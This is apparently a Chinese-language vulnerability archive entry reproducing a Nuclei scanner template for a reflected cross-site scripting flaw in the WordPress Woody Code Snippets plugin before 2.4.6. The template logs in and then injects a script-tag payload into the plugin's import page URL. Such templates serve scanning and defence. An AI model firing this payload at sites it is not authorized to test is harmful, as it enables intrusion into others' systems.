---
title: 'wp-insert-php-xss: WordPress Woody Code Snippets <2.4.6 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: wp-insert-php-xss
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-insert-php-xss.yaml
biupoc_url: https://poc.biu.life/ti/w1mOkVJOK7Afk6NIbf4RsHg8zL5_UjXG7BGYHlYLu5UcCZn-duSTR1DP7XSewSKc28sc5NQqOZ3gIG9mJKrBeYqYJEeA69wdKrdz9xJjrAEGN7HzInNbuP4QQHl5hwRkOmXf
references:
- https://wpscan.com/vulnerability/6d6761b7-0c17-4428-8748-2179732030a3/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/insert-php/woody-code-snippets-245-reflected-cross-site-scripting
- https://docs.escape.tech/documentation/platform/vulnerabilities/wp_insert_php_xss/
- https://patchstack.com/database/wordpress/plugin/insert-php/vulnerability/wordpress-woody-code-snippets-plugin-2-4-5-reflected-cross-site-scripting-xss-vulnerability
- https://sploitus.com/exploit?id=WPEX-ID:6D6761B7-0C17-4428-8748-2179732030A3
- https://wpscan.com/plugin/insert-php/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/insert-php
- https://seguridadwp.es/vulnerabilidades-wp/2022/06/insert-php-xss-2-4-6-f169151b
- https://patchstack.com/database/wordpress/plugin/insert-php/vulnerability/wordpress-woody-code-snippets-plugin-2-4-10-cross-site-scripting-xss-vulnerability
---

# wp-insert-php-xss: WordPress Woody Code Snippets <2.4.6 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/w1mOkVJOK7Afk6NIbf4RsHg8zL5_UjXG7BGYHlYLu5UcCZn-duSTR1DP7XSewSKc28sc5NQqOZ3gIG9mJKrBeYqYJEeA69wdKrdz9xJjrAEGN7HzInNbuP4QQHl5hwRkOmXf) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wp-insert-php-xss
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Woody Code Snippets plugin before 2.4.6 contains a cross-site scripting vulnerability. It does not escape generated URLs before outputting them back in an attribute.

## PoC

```yaml
id: wp-insert-php-xss

info:
  name: WordPress Woody Code Snippets <2.4.6 - Cross-Site Scripting
  author: Akincibor,DhiyaneshDk
  severity: high
  description: WordPress Woody Code Snippets plugin before 2.4.6 contains a cross-site scripting vulnerability. It does not escape generated URLs before outputting them back in an attribute.
  reference:
    - https://wpscan.com/vulnerability/6d6761b7-0c17-4428-8748-2179732030a3
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    verified: true
    max-request: 2
  tags: xss,wp,wordpress,authenticated,woody,wpscan,wp-plugin,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/edit.php?post_type=wbcr-snippets&page=import-wbcr_insert_php&a"><script>alert(1)</script> HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'import-wbcr_insert_php&a\"><script>alert(1)</script>"'
          - 'Woody Code Snippets Import'
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 490a0046304402204d6cb9adcc1619aaf46f83b64d7a47028282fb720a71436df4069d149bc81476022015081c39d5fcf44199d7ae887de87b93d23b4b86ff734962d40ed521dc09be82:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-insert-php-xss-wordpress-woody-code-snippets-2-4-6-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-insert-php-xss-wordpress-woody-code-snippets-2-4-6-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-insert-php-xss.yaml
- https://wpscan.com/vulnerability/6d6761b7-0c17-4428-8748-2179732030a3/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/insert-php/woody-code-snippets-245-reflected-cross-site-scripting
- https://docs.escape.tech/documentation/platform/vulnerabilities/wp_insert_php_xss/
- https://patchstack.com/database/wordpress/plugin/insert-php/vulnerability/wordpress-woody-code-snippets-plugin-2-4-5-reflected-cross-site-scripting-xss-vulnerability
- https://sploitus.com/exploit?id=WPEX-ID:6D6761B7-0C17-4428-8748-2179732030A3
- https://wpscan.com/plugin/insert-php/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/insert-php
- https://seguridadwp.es/vulnerabilidades-wp/2022/06/insert-php-xss-2-4-6-f169151b
- https://patchstack.com/database/wordpress/plugin/insert-php/vulnerability/wordpress-woody-code-snippets-plugin-2-4-10-cross-site-scripting-xss-vulnerability
